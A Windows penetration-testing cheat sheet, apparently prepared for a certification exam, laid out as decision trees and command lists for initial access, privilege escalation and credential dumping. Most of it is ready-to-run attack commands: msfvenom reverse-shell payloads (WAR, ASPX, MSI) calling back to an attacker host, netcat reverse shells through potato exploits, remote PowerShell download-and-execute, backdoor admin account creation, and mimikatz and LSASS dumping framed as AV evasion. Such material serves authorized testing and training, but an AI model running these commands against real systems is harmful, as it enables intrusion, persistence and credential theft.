
## 🪟 Standalone Windows Box Methodology

> [!ABSTRACT]
> **WINDOWS FLOW**
> Initial access → whoami /all → token privileges → services/registry/tasks/credentials/files → exploit → verify SYSTEM.
>


### [ ] Decision Tree — Windows Initial Access
> [!ABSTRACT]
> **TACTICAL ROUTE**
> Use this as the branch point. Check each applicable path before moving on.
>

> [!EXAMPLE]
> **Decision Tree — Windows Initial Access**
>
```
NMAP OUTPUT
│
├── SMB (445)?
│   ├── null session → shares → interesting files → creds
│   ├── MS17-010 vulnerable? → EternalBlue → SYSTEM
│   └── Guest/found creds → PSExec/WMIexec
│
├── Web (80/443/8080)?
│   ├── Same as Linux web attacks
│   ├── IIS? → check /aspnet_client, WebDAV
│   └── Tomcat? → /manager/html → deploy WAR shell
│
├── MSSQL (1433)?
│   └── [SEE SECTION 6 — FULL MSSQL CHAIN]
│
├── WinRM (5985)?
│   └── evil-winrm -i <TARGET_IP> -u user -p pass
│
├── RDP (3389)?
│   ├── BlueKeep (Win7/2008)?
│   └── Use found creds: rdesktop / xfreerdp
│
└── FTP (21)?
    └── anonymous + writable + webroot overlap → upload ASPX shell


```


### [ ] Windows Initial Access Commands

> [!EXAMPLE]
> **Windows Initial Access Commands**
>
```
# EternalBlue MS17-010:
nmap --script smb-vuln-ms17-010 -p 445 <TARGET_IP>
python3 ms17_010_shellcode.py <TARGET_IP>    # manual
# msf: use exploit/windows/smb/ms17_010_eternalblue (if your 1 allowed Metasploit machine)

# Tomcat Manager WAR deploy:
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<LHOST> LPORT=4444 -f war -o shell.war
curl -u admin:admin -T shell.war "http://<TARGET_IP>:8080/manager/text/deploy?path=/shell"
curl http://<TARGET_IP>:8080/shell/

# WebDAV:
davtest -url http://<TARGET_IP>
cadaver http://<TARGET_IP>
# Upload ASPX:
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=4444 -f aspx -o shell.aspx
curl -T shell.aspx http://<TARGET_IP>/uploads/shell.aspx

# WinRM with password:
evil-winrm -i <TARGET_IP> -u Administrator -p 'Password123'
# WinRM with hash:
evil-winrm -i <TARGET_IP> -u Administrator -H <NTLM_HASH>

```


### [ ] Windows Privilege Escalation Checklist
> [!ATTENTION]
> **POST-EXPLOIT CHECKPOINT**
> Run automated enumeration, then manually verify the high-value findings. Do not stop at the first non-result.
>

> [!EXAMPLE]
> **Windows Privilege Escalation Checklist**
>
```
# ═══════════════════════════════════════════════════════════
# STEP 1 — AUTOMATED
# ═══════════════════════════════════════════════════════════
# Host on attacker:
python3 -m http.server 80

# Run WinPEAS:
powershell -c "Invoke-WebRequest http://<LHOST>/winPEASany.exe -OutFile C:\Windows\Temp\wp.exe"
C:\Windows\Temp\wp.exe > C:\Windows\Temp\out.txt 2>&1
type C:\Windows\Temp\out.txt

# PowerUp:
powershell -ep bypass -c "IEX(New-Object Net.WebClient).DownloadString('http://<LHOST>/PowerUp.ps1'); Invoke-AllChecks"

# ═══════════════════════════════════════════════════════════
# STEP 2 — MANUAL CHECKS
# ═══════════════════════════════════════════════════════════

# ── Context ─────────────────────────────────────────────────
whoami /all          # Full token + privileges — READ THIS CAREFULLY
systeminfo           # OS version, hotfixes → patch level
wmic qfe list brief  # Installed KB patches

# ── Token Privileges (check whoami /priv) ────────────────────
# SeImpersonatePrivilege  → GodPotato/PrintSpoofer/JuicyPotato → SYSTEM
# SeAssignPrimaryToken    → GodPotato/JuicyPotato → SYSTEM
# SeBackupPrivilege       → read any file (SAM/NTDS) → dump hashes
# SeRestorePrivilege      → write any file → DLL hijack
# SeTakeOwnershipPrivilege→ take ownership of any file
# SeDebugPrivilege        → dump LSASS → hashes
# SeLoadDriverPrivilege   → load malicious driver → SYSTEM

# SeImpersonate/SeAssignPrimaryToken:
.\GodPotato-NET4.exe -cmd "cmd /c whoami > C:\Windows\Temp\proof.txt"
.\GodPotato-NET4.exe -cmd "cmd /c net user hax Password123! /add && net localgroup administrators hax /add"
.\PrintSpoofer64.exe -i -c "cmd /c whoami"
.\PrintSpoofer64.exe -c "C:\Windows\Temp\nc.exe <LHOST> 4444 -e cmd"
# JuicyPotatoNG (newer systems):
.\JuicyPotatoNG.exe -t * -p "C:\Windows\Temp\nc.exe" -a "<LHOST> 4444 -e cmd"

# SeBackupPrivilege → read SAM:
reg save HKLM\SAM C:\Temp\SAM
reg save HKLM\SYSTEM C:\Temp\SYSTEM
reg save HKLM\SECURITY C:\Temp\SECURITY
# Transfer to attacker → secretsdump:
secretsdump.py -sam SAM -system SYSTEM -security SECURITY LOCAL

# ── Services ────────────────────────────────────────────────
# Unquoted service paths:
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "C:\Windows\\"
# If: C:\Program Files\Some App\service.exe
# Can write: C:\Program.exe → runs as SYSTEM

# Writable service binary:
accesschk.exe -uwcqv * /accepteula 2>nul | findstr "RW\|WD"
# If writable:
sc stop <SERVICE_NAME>
copy shell.exe "C:\path\to\service.exe"
sc start <SERVICE_NAME>

# Weak service permissions:
accesschk.exe -uwcqv "<USERNAME>" * /accepteula
sc config <SERVICE_NAME> binpath= "cmd /c net user hax Pass123! /add"
sc stop <SERVICE_NAME> && sc start <SERVICE_NAME>
sc config <SERVICE_NAME> binpath= "cmd /c net localgroup administrators hax /add"
sc stop <SERVICE_NAME> && sc start <SERVICE_NAME>

# ── Registry ────────────────────────────────────────────────
# AlwaysInstallElevated (check BOTH keys):
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
# Both = 0x1 → exploit:
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=4444 -f msi -o evil.msi
msiexec /quiet /qn /i C:\Temp\evil.msi

# Autologon credentials:
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon"
# Look for DefaultUserName, DefaultPassword, DefaultDomainName

# Passwords in registry:
reg query HKLM /f password /t REG_SZ /s 2>nul | findstr /i "password"
reg query HKCU /f password /t REG_SZ /s 2>nul

# ── Scheduled Tasks ─────────────────────────────────────────
schtasks /query /fo LIST /v | findstr /i "run as\|task name\|next run\|program"
# Find SYSTEM tasks with writable binary path → replace binary

# ── Stored Credentials ──────────────────────────────────────
cmdkey /list
# Found stored creds → runas:
runas /savecred /user:<DOMAIN>\<USER> "cmd.exe /c whoami > C:\Temp\w.txt"
runas /savecred /user:Administrator "C:\Temp\nc.exe <LHOST> 4444 -e cmd"  # needs ncat/specific build

# ── DLL Hijacking ───────────────────────────────────────────
# Find processes with missing DLLs (use Procmon or:)
# Look for DLLs in writable directories loaded by privileged processes
# Check PATH directories for writability:
$env:PATH -split ";" | % { if (Test-Path $_) { (Get-Acl $_).Access } }

# ── Interesting Files ────────────────────────────────────────
# PowerShell history (GOLD MINE):
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt

# Web configs:
type C:\inetpub\wwwroot\web.config
type C:\xampp\passwords.txt
type C:\xampp\apache\conf\httpd.conf

# Common credential locations:
dir /s /b C:\*.txt C:\*.xml C:\*.conf C:\*.config C:\*.ini 2>nul | findstr /i "pass cred secret"
dir /s /b C:\Users\ 2>nul | findstr /i "password\|creds\|credentials\|secret"

# Unattended install files:
type C:\Windows\Panther\unattend.xml
type C:\Windows\system32\sysprep\sysprep.xml
type C:\Windows\system32\sysprep.inf

```


### [ ] Dump Credentials (Windows Post-Exploitation)
> [!WARNING]
> **LOCKOUT / OPSEC CHECK**
> Know the authentication policy before spraying or brute-forcing. Record valid credentials immediately.
>

> [!EXAMPLE]
> **Dump Credentials (Windows Post-Exploitation)**
>
```
# On-machine mimikatz:
.\mimikatz.exe
privilege::debug
sekurlsa::logonpasswords       # cleartext + NTLM
sekurlsa::wdigest              # cleartext (older systems)
lsadump::sam                   # local SAM hashes
lsadump::lsa /patch            # LSA secrets
lsadump::cache                 # cached domain creds

# LSASS dump (AV evasion — no mimikatz binary needed):
# Task Manager → lsass.exe → Create dump file → transfer → parse on attacker
# Or:
procdump.exe -accepteula -ma lsass.exe C:\Temp\lsass.dmp
# Parse on attacker:
pypykatz lsa minidump lsass.dmp

# Remote SAM dump (from attacker with admin creds):
secretsdump.py <DOMAIN>/<USER>:<PASS>@<TARGET_IP>
secretsdump.py -hashes <LM_HASH>:<NTLM_HASH> <DOMAIN>/<USER>@<TARGET_IP>
nxc smb <TARGET_IP> -u user -p pass --sam
nxc smb <TARGET_IP> -u user -p pass -M lsassy

```


### [ ] Windows PrivEsc Decision Tree
> [!ABSTRACT]
> **TACTICAL ROUTE**
> Use this as the branch point. Check each applicable path before moving on.
>

> [!EXAMPLE]
> **Windows PrivEsc Decision Tree**
>
```
whoami /priv → SeImpersonatePrivilege or SeAssignPrimaryToken?
    └── GodPotato / PrintSpoofer / JuicyPotatoNG → SYSTEM ✓

whoami /priv → SeBackupPrivilege?
    └── reg save SAM+SYSTEM → secretsdump → hashes → PTH → SYSTEM ✓

AlwaysInstallElevated (both keys = 1)?
    └── msiexec malicious.msi → SYSTEM ✓

Unquoted service path + writable intermediate dir?
    └── Place binary in unquoted path → restart service → SYSTEM ✓

Writable service binary or weak service perms?
    └── Replace/modify → restart → SYSTEM ✓

cmdkey stored credentials?
    └── runas /savecred → higher priv shell ✓

Autologon password in registry?
    └── Reuse credentials elsewhere ✓

Scheduled task running as SYSTEM with writable script?
    └── Modify script → wait/trigger → SYSTEM ✓

PowerShell history contains passwords?
    └── Reuse credentials → PTH / direct access ✓

Nothing works? → check systeminfo patches → unpatched CVE


```


---

